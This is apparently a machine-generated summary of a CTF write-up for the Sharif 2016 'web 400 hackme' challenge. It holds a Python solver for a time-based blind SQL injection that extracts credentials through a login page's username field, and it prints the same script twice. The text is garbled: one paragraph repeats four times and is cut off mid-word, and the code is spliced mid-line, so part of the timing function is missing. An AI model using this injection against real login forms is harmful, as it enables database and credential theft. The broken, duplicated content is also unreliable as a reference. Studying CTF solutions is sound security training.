# web 400 hackme

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F43C1DA9ECA7C85B`
> Repository: p4-team/ctf
> Original path: 2016-02-05-sharif/web_400_hackme/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-02-05-sharif/web_400_hackme/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2016 02 05 Sharif
**Difficulty:** 

## Description

Hack me, please ENG PL We enter site that authors of challenge had given to us: We quickly find SQLi inside username field. After CTF, while reading writeups from other teams, we learned that it was possible to get results into formatted table directly (so no blind SQLi). But we didn't manege to exploit it so we did something more *fun* and *massively overcomplicated* - timing attack. Our solver, checking each character and sleeping few seconds in case of match: We managed to extract username and password from database that way - 26a340b11385ebc2db3b462ec2fdfda4. Password is hash from catchme8. We were really disapointed when it turned out that this was only first step in this challenge: Mos

## Concept

Hack me, please ENG PL We enter site that authors of challenge had given to us: We quickly find SQLi inside username field. After CTF, while reading writeups from other teams, we learned that it was possible to get results into formatted table directly (so no blind SQLi). But we didn't manege to exploit it so we did something more *fun* and *massively overcomplicated* - timing attack. Our solver, checking each character and sleeping few seconds in case of match: We managed to extract username and password from database that way - 26a340b11385ebc2db3b462ec2fdfda4. Password is hash from catchme8. We were really disapointed when it turned out that this was only first step in this challenge: Mos

## Objective

Reproduce the documented solution for web 400 hackme and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HackMe (Web, 400p)
- HackMe (Web, 400p) (command 2)

## Tools

python, file

## Phases

### analysis: HackMe (Web, 400p)

Hack me, please ENG PL We enter site that authors of challenge had given to us: We quickly find SQLi inside username field. After CTF, while reading writeups from other teams, we learned that it was possible to get results into formatted table directly (so no blind SQLi). But we didn't manege to exploit it so we did something more *fun* and *massively overcomplicated* - timing attack. Our solver, checking each character and sleeping few seconds in case of match: We managed to extract username an

```python
import requests
import datetime

url = 'http://ctf.sharif.edu:35455/chal/hackme/6bfd0c2a2e01cf06/login.php'

last_token = 'd917611f76268fe2ede99beea2b3c768'

def request(query):
    global last_token
    exploit = "kot' + ({}) + 'kot".format(query)
    r = requests.post(url, data={
        'Login': 'Login',
        'username': exploit,
        'user_token': last_token,
        'password': 'kot',
    }, cookies={
        'PHPSESSID': 'xxx',
        'SUCTF_SESSION_ID': 'xxx',
        'TEST': 'xxx'
    })
    
    resp = r.text
    magic = " 5:
                print
                print table, column, ndx, c, diff
                return c

request("select 'warmup'")

for i in range(32):
    timing_attack2(i, 'user', 'password')
```

### analysis: HackMe (Web, 400p) (command 2)

Hack me, please ENG PL We enter site that authors of challenge had given to us: We quickly find SQLi inside username field. After CTF, while reading writeups from other teams, we learned that it was possible to get results into formatted table directly (so no blind SQLi). But we didn't manege to exploit it so we did something more *fun* and *massively overcomplicated* - timing attack. Our solver, checking each character and sleeping few seconds in case of match: We managed to extract username an

```python
import requests
import datetime

url = 'http://ctf.sharif.edu:35455/chal/hackme/6bfd0c2a2e01cf06/login.php'

last_token = 'd917611f76268fe2ede99beea2b3c768'

def request(query):
    global last_token
    exploit = "kot' + ({}) + 'kot".format(query)
    r = requests.post(url, data={
        'Login': 'Login',
        'username': exploit,
        'user_token': last_token,
        'password': 'kot',
    }, cookies={
        'PHPSESSID': 'xxx',
        'SUCTF_SESSION_ID': 'xxx',
        'TEST': 'xxx'
    })
    
    resp = r.text
    magic = " 5:
                print
                print table, column, ndx, c, diff
                return c

request("select 'warmup'")

for i in range(32):
    timing_attack2(i, 'user', 'password')
```

## Source

- Repository: `p4-team/ctf`
- Path: `2016-02-05-sharif/web_400_hackme/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-02-05-sharif/web_400_hackme/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
